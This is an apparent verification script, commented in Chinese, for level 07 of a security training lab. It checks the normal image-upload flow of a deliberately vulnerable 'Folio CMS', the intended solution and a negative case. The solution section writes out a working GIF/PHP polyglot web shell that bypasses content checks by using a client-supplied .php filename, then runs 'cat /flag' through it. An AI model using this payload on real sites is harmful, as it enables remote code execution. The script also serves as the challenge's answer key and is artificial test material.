#!/usr/bin/env bash
# 第 07 关验收：正常业务 / 预期解（图片前缀多态）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8087

b64() { base64 -w0 | tr '+/' '-_' | tr -d '='; }
COOKIE="$TMP/cookies"

echo "== 第 07 关 · Folio CMS 封面工坊 =="
lab_down; lab_up; lab_wait /healthz.php

printf '\n[1] 正常业务\n'
info=$(printf '{"name":"mug-cover.png","type":"image/png","size":3022}' | b64)
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "sku=FOL-101" -F "file_info=$info" -F "cover=@$HERE/src/seed/mug-cover.png" -c "$COOKIE" \
  "$BASE/cover.php" || true)
assert_contains "$redir" "saved=mug-cover.png" "合法封面保存并回到商品页"
page=$(curl -sS -b "$COOKIE" "$BASE/product.php?sku=FOL-101")
assert_contains "$page" "mug-cover.png" "订单预览引用新封面"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/media/mug-cover.png")" "200" "封面文件可直接打开"
assert_contains "$(curl -sS "$BASE/shop.php")" "岩灰马克杯" "商品列表保留业务内容"

printf '\n[2] 预期解（图片内容 + 客户端文件名）\n'
base64 -d > "$TMP/poly.gif" <<'B64'
R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==
B64
printf '<?php echo "RCE:" . shell_exec($_REQUEST["c"] ?? "id"); ?>' >> "$TMP/poly.gif"
info=$(printf '{"name":"cover.php","type":"image/gif","size":999}' | b64)
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "sku=FOL-102" -F "file_info=$info" -F "cover=@$TMP/poly.gif;filename=local-upload.gif" -c "$COOKIE" \
  "$BASE/cover.php" || true)
assert_contains "$redir" "saved=cover.php" "图片内容通过校验且沿用客户端文件名"
out=$(curl -sS "$BASE/media/cover.php?c=cat%20/flag" | tr -d '\000' || true)
assert_contains "$out" "$FLAG" "保存后的文件被当作脚本执行并读到 flag"
assert_contains "$(curl -sS -b "$COOKIE" "$BASE/product.php?sku=FOL-102")" "/media/cover.php" "订单预览引用该封面"

printf '\n[3] 反例\n'
printf '<?php echo "RCE:"; ?>' > "$TMP/pure.php"
info=$(printf '{"name":"pure.php","type":"image/png","size":26}' | b64)
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "sku=FOL-103" -F "file_info=$info" -F "cover=@$TMP/pure.php" \
  "$BASE/cover.php" || true)
assert_contains "$redir" "error=type" "纯脚本文本被内容校验拒绝"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/media/pure.php")" "404" "被拒绝的文件没有落盘"
assert_not_contains "$(curl -sS "$BASE/product.php?sku=FOL-103")" "pure.php" "订单预览没有记录被拒绝的文件"

printf '\n[4] 无剧透\n'
lab_spoiler /shop.php '/product.php?sku=FOL-101' /_folio/assets/admin.js

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz.php
info=$(printf '{"name":"again.png","type":"image/png","size":3022}' | b64)
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "sku=FOL-101" -F "file_info=$info" -F "cover=@$HERE/src/seed/cover-sample.png" -c "$COOKIE" "$BASE/cover.php" || true)
assert_contains "$redir" "saved=again.png" "重置后正常封面流程仍成立"

lab_finish
